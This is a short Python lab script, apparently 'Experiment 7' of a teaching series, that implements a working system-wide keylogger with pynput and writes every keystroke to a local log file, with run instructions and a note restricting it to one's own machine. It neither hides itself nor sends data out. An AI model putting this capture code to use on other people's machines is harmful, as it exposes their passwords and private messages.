#!/usr/bin/env python3
from pynput import keyboard

LOG_FILE = "keystrokes.log"

def on_press(key):
    if key == keyboard.Key.esc:      # ESC stops the logger (on X11)
        return False                 # returning False stops the listener
    try:
        char = key.char              # normal character keys
    except AttributeError:
        char = f"[{key}]"            # special keys (space, enter, shift...)
    with open(LOG_FILE, "a") as f:
        f.write(char)

listener = keyboard.Listener(on_press=on_press)
listener.start()
print("Logging to", LOG_FILE, "- press ESC or Ctrl+C to stop")
try:
    listener.join()
except KeyboardInterrupt:            # Ctrl+C always works
    listener.stop()
    print("\nStopped.")


# =============================================================================
# EXPERIMENT 7 - KEYLOGGER (Method A: pynput)        [instructions below]
# =============================================================================
# Use on an X11 session (no root needed). Educational use on your OWN machine only.
#
# INSTRUCTIONS
#   1. pip install pynput
#   2. python3 experiment7_keylogger_pynput.py
#   3. type a few words anywhere, press ESC (or Ctrl+C) to stop
#   4. cat keystrokes.log
#
# Check your session first:  echo $XDG_SESSION_TYPE
#   x11     -> use this (Method A)
#   wayland -> use Method B (experiment7_keylogger_keyboard.py)
#
# NOTE: ESC is checked inside on_press and returns False to stop the listener;
#       Ctrl+C is caught for a clean exit. keystrokes.log is created on the first
#       key captured, in the folder you ran from.
# =============================================================================
